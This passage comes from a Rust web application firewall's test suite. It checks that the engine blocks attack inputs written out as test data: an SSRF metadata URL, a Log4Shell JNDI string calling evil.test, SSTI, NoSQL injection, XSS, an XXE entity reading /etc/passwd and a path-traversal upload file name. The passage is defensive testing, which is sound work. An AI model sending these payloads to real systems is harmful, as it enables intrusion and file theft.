                excluded_paths: Vec::new(),
                inspect_multipart: false,
            }),
        };
        let merged = effective_host_settings(&global, &policy);
        assert_eq!(merged.mode, WafMode::Monitor);
        assert_eq!(merged.threshold, 9);
        assert_eq!(merged.rules.len(), 2);
        assert_eq!(merged.body_inspection.mode, BodyInspectionMode::Off);
        assert_eq!(merged.body_inspection_limit_bytes, Some(1024));
        assert_eq!(global.mode, WafMode::Block);
        assert_eq!(global.threshold, 5);

        global.rule_mode = RuleMode::CustomOnly;
        let custom_merged = effective_host_settings(
            &global,
            &HostWafPolicy {
                rule_mode: Some(RuleMode::CustomOnly),
                custom_rules: policy.custom_rules,
                ..Default::default()
            },
        );
        assert_eq!(custom_merged.rules.len(), 1);
        assert_eq!(custom_merged.rules[0].id, "host-rule");
    }

    #[test]
    fn header_name_scan_and_new_builtin_categories_detect_attacks() {
        let mut cfg = settings(5, Vec::new());
        cfg.paranoia_level = 3;
        let waf = WafEngine::from_settings(&cfg).unwrap();

        let mut hdr_req = get_request(b"/");
        hdr_req.insert_header("X-Script-Evil", "ok").unwrap();
        let mut custom_cfg = settings(
            5,
            vec![RuleConfig {
                id: "hdr-name-hit".to_string(),
                category: "custom".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Headers,
                pattern: "x-script-evil".to_string(),
                score: 5,
                ..Default::default()
            }],
        );
        custom_cfg.rule_mode = RuleMode::CustomOnly;
        let custom_waf = WafEngine::from_settings(&custom_cfg).unwrap();
        assert!(custom_waf.inspect(&hdr_req).blocked);

        let ssrf_req = get_request(b"/?url=http://169.254.169.254/latest/meta-data/");
        assert!(waf.inspect(&ssrf_req).blocked);
        let jndi_req = get_request(b"/?q=${jndi:ldap://evil.test/a}");
        assert!(waf.inspect(&jndi_req).blocked);
        let ssti_req = get_request(b"/?t={{config.__class__.__mro__}}");
        assert!(waf.inspect(&ssti_req).blocked);
        let nosqli_req = get_request(b"/?filter[$ne]=1");
        assert!(waf.inspect(&nosqli_req).blocked);
        let null_req = get_request(b"/?file=index.php%00.png");
        assert!(
            waf.inspect(&null_req)
                .matched
                .iter()
                .any(|m| m.category.as_ref() == "protocol")
        );
    }

    #[test]
    fn structured_body_inspection_json_xml_and_multipart() {
        let mut cfg = settings(5, Vec::new());
        cfg.body_inspection.inspect_multipart = true;
        let waf = WafEngine::from_settings(&cfg).unwrap();

        // JSON unicode escape decoded by serde_json before scanning
        let json_body = br#"{"msg":"\u003cscript\u003ealert(1)\u003c/script\u003e"}"#;
        let json_v = waf.inspect_body_structured(json_body, Some("application/json"), 0, &[]);
        assert!(json_v.blocked, "{json_v:?}");

        // XML XXE external entity
        let xml_body = br#"<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>"#;
        let xml_v = waf.inspect_body_structured(xml_body, Some("application/xml"), 0, &[]);
        assert!(xml_v.blocked, "{xml_v:?}");
        assert!(xml_v.matched.iter().any(|m| m.category.as_ref() == "xxe"));

        // Multipart: malicious text field caught, binary image payload skipped
        assert_eq!(
            waf.should_inspect_body("/upload", Some("multipart/form-data; boundary=BOUND")),
            (true, false)
        );
        let mp_bad = concat!(
            "--BOUND\r\n",
            "Content-Disposition: form-data; name=\"file\"; filename=\"../../etc/passwd\"\r\n",
            "Content-Type: image/png\r\n\r\n",
            "<script>ignored_in_binary_part</script>\r\n",
            "--BOUND--\r\n"
        );
        let mp_v = waf.inspect_body_structured(
            mp_bad.as_bytes(),
            Some("multipart/form-data; boundary=BOUND"),
            0,
            &[],
        );
        assert!(
            mp_v.matched
                .iter()
                .any(|m| m.id.as_ref() == "lfi-dotdot-slash")
        );
        assert!(
            !mp_v
                .matched
                .iter()
                .any(|m| m.id.as_ref() == "xss-script-tag")
        );
    }

    #[test]
    fn chained_rule_requires_all_conditions_and_respects_negate() {
        let mut cfg = settings(
            5,
            vec![RuleConfig {
                id: "chain-admin".to_string(),
                category: "custom".to_string(),
                kind: ConfigRuleKind::Literal,
                target: RuleTarget::Path,
                pattern: "/admin".to_string(),
                score: 5,
                chain: vec![crate::config::ChainCondition {
                    kind: ConfigRuleKind::Literal,
                    target: RuleTarget::Headers,
                    pattern: "trusted-ok".to_string(),
                    transforms: Vec::new(),
                    negate: true,
                }],
                ..Default::default()
            }],
        );
        cfg.rule_mode = RuleMode::CustomOnly;
        let waf = WafEngine::from_settings(&cfg).unwrap();

        let untrusted = get_request(b"/admin/panel");
        assert!(waf.inspect(&untrusted).blocked);

        let mut trusted = get_request(b"/admin/panel");
        trusted.insert_header("X-Auth", "trusted-ok").unwrap();
        assert!(!waf.inspect(&trusted).blocked);

        let public = get_request(b"/home");
        assert!(!waf.inspect(&public).blocked);
    }
}
